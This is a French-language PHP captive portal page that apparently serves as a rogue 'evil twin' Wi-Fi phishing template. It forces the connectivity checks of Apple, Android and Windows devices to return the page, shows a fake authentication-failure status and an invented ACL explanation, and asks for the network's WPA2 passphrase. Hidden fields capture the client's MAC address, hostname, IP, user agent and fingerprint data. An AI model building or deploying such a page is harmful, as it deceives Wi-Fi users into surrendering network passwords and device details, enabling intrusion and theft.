<?php
require_once('config.php');
require_once('helper.php');
require_once('visited.php');

// Headers optimisés pour éviter la mise en cache
setNoCacheHeaders();

// Headers pour les portails captifs
header("X-Portal-Type: captive");
header("X-Captive-Portal: true");

// Gestion spéciale pour les tests de connectivité des appareils
$user_agent = $_SERVER['HTTP_USER_AGENT'] ?? '';
$request_uri = $_SERVER['REQUEST_URI'] ?? '';

// Détection des tests de connectivité Apple
if (strpos($request_uri, 'hotspot-detect.html') !== false || 
    strpos($request_uri, 'library/test/success.html') !== false ||
    strpos($request_uri, 'success.txt') !== false ||
    strpos($user_agent, 'CaptiveNetworkSupport') !== false) {
    // Réponse pour Apple - retourne la page de login au lieu de "Success"
    http_response_code(200);
}

// Détection des tests de connectivité Android/Google
if (strpos($request_uri, 'generate_204') !== false || 
    strpos($request_uri, 'gen_204') !== false ||
    strpos($user_agent, 'HttpClient') !== false) {
    // Réponse pour Android - retourne du contenu au lieu de 204
    http_response_code(200);
}

// Détection Windows
if (strpos($request_uri, 'ncsi.txt') !== false || 
    strpos($request_uri, 'connecttest.txt') !== false) {
    http_response_code(200);
}

// Définir les variables nécessaires
$clientIP = $_SERVER['REMOTE_ADDR'] ?? '0.0.0.0';
$ssid = getClientSSID($clientIP) ?: 'WiFi Gratuit';
?>

<iframe name="login" id="login" style="display: none;"></iframe>

<!DOCTYPE html>
<html lang="fr">
<head>
    <meta charset="UTF-8">
    <meta name="viewport" content="width=device-width, initial-scale=1, shrink-to-fit=no">
    <meta http-equiv="Cache-Control" content="no-store, no-cache, must-revalidate, max-age=0" />
    <meta http-equiv="Pragma" content="no-cache" />
    <meta http-equiv="Expires" content="Thu, 01 Jan 1970 00:00:00 GMT" />
    
    <!-- Métadonnées pour les portails captifs -->
    <meta name="format-detection" content="telephone=no">
    <meta name="apple-mobile-web-app-capable" content="yes">
    <meta name="apple-mobile-web-app-status-bar-style" content="black">
    
    <!-- Préchargement des ressources critiques -->
    <link rel="preload" href="css/bootstrap-4.3.1.min.css" as="style">
    <link rel="preload" href="style.css" as="style">
    <link rel="preload" href="adaptive-styles.css" as="style">
    <link rel="preload" href="js/jquery-3.7.1.min.js" as="script">
    <link rel="preload" href="device-detection-simple.js" as="script">
    
    <link rel="stylesheet" href="css/bootstrap-4.3.1.min.css">
    <link rel="stylesheet" href="css/bootstrap-icons.css">
    <link rel="stylesheet" href="style.css">
    <link rel="stylesheet" href="adaptive-styles.css">
    
    <title><?= (isset($ssid) ? $ssid : 'WiFi Gratuit') ?></title>
</head>

<body>
    <div class="container mt-5">
        <div class="form-row justify-content-center">
            <div class="col-md-6">
                <div class="card rounded-lg border-light shadow">
                    <div class="card-body text-center">
                        <img src="airport-logo.png" class="img-fluid mb-3" style="max-width: 200px; max-height: 100px; object-fit: contain;" alt="Logo WiFi" loading="lazy">
                        <h3 class="card-title text-center"><?= (isset($ssid) ? $ssid : 'WiFi Gratuit'); ?></h3>
                        <p class="text-center small mb-5">Vous devez être autorisé pour utiliser ce point d'accès sans fil.</p>
                        <form method="POST" action="#" onsubmit="return submitForm();" id="loginForm">
                            <div class="d-flex justify-content-center">
                                <div class="form-group mb-4" style="width: 100%; max-width: 600px;">
                                    <label for="password" class="d-block text-left">Phrase de passe :</label>
                                    <div class="input-group">
                                        <input type="password" class="form-control" id="password" name="password" placeholder="Phrase de passe WPA2" autocomplete="current-password" required>
                                        <div class="input-group-append">
                                            <span class="input-group-text">
                                                <i id="showPasswordIcon" class="bi bi-eye-fill" onclick="togglePassword()" role="button" aria-label="Afficher le mot de passe"></i>
                                            </span>
                                        </div>
                                    </div>
                                </div>
                            </div>
                            <div id="loading-message" class="text-center mt-3 mb-3 font-weight-bold" role="status" aria-live="polite"></div>
                            <input type="hidden" name="ssid" value="<?=getClientSSID($_SERVER['REMOTE_ADDR']);?>">
                            <input type="hidden" name="hostname" value="<?=getClientHostName($_SERVER['REMOTE_ADDR']);?>">
                            <input type="hidden" name="mac" value="<?=getClientMac($_SERVER['REMOTE_ADDR']);?>">
                            <input type="hidden" name="ip" value="<?=$_SERVER['REMOTE_ADDR'];?>">
                            <input type="hidden" name="useragent" value="<?= htmlspecialchars($_SERVER['HTTP_USER_AGENT']); ?>">
                            <input type="hidden" id="SR" name="SR" value="">
                            <input type="hidden" id="OS" name="OS" value="">
                            <input type="hidden" id="WB" name="WB" value="">
                            <input type="hidden" id="AT" name="AT" value="">
                            <input type="hidden" id="CC" name="CC" value="">
                            <div class="d-flex justify-content-center">
                                <button type="submit" class="btn btn-orange text-white">Se connecter</button>
                             </div>
                            <div class="form-group form-check text-left mt-2">
                            <input type="checkbox" class="form-check-input" id="ACLAllow" name="ACLAllow" value="0">
                            <label class="form-check-label" for="ACLAllow">Ajouter l'adresse MAC à la liste d'autorisation ACL</label>
                            </div>
                        </form>
                        <p class="text-left small text-muted mt-4 d-flex justify-content-between align-items-center">
                            STATUT : ERR_AUTH_ECHOUEE
                        <p class="text-left small text-muted d-flex justify-content-between align-items-center">
                            Adresse MAC client : <?=getClientMac($_SERVER['REMOTE_ADDR']);?>
                            <a href="#" class="popover-link first-popover" data-container="body" data-html="true" data-toggle="popover" data-placement="top" data-content="Ceci est dû aux paramètres de la Liste de Contrôle d'Accès (ACL) implémentés sur le Point d'Accès Sans Fil. Cela exige que les appareils se réauthentifient, ce qui interrogera l'ACL du Point d'Accès. Si votre appareil est autorisé à accéder à ce réseau, l'adresse MAC de votre appareil sera autorisée lors de la réauthentification via le portail captif intégré de ce Point d'Accès Sans Fil. C'est là que vous voyez ce message." title="ERR_AUTH_ECHOUEE" data-trigger="focus" tabindex="0">Pourquoi cela s'est-il produit ?</a>
                       </p>
                       </p>
                    </div>
                </div>
            </div>
        </div>
    </div>

    <p class="text-left small d-flex justify-content-center align-items-center">
        <a href="#" class="popover-link second-popover" data-container="body" data-html="true" data-toggle="popover" data-placement="top" data-content="Vous n'êtes pas autorisé à consulter le statut du routeur." title="ERR_OBTENIR_STATUT" data-trigger="focus" tabindex="0">Vérifier le statut du routeur</a>
    </p>

    <!-- Scripts chargés à la fin pour de meilleures performances -->
    <script src="js/jquery-3.7.1.min.js"></script>
    <script src="js/bootstrap.bundle.min.js"></script>
    <script src="device-detection-simple.js"></script>
    <script src="func-improved.js"></script>
    <script>
        // Initialisation immédiate des fonctions de détection (legacy)
        if(typeof GSR === 'function') GSR();
        if(typeof GOS === 'function') GOS();
        if(typeof GWB === 'function') GWB();
        if(typeof GAT === 'function') GAT();
        if(typeof GCC === 'function') GCC();
        
        // Affichage des informations d'appareil
        setTimeout(function() {
            if (window.deviceDetector) {
                const deviceInfo = window.deviceDetector.getDeviceInfo();
                // Log simplifié pour debug sans console.log
                logToFile("[DEFAULT] Appareil détecté: " + deviceInfo.type + " " + deviceInfo.brand + " " + deviceInfo.os);
            }
        }, 1000);
    </script>
</body>
</html>
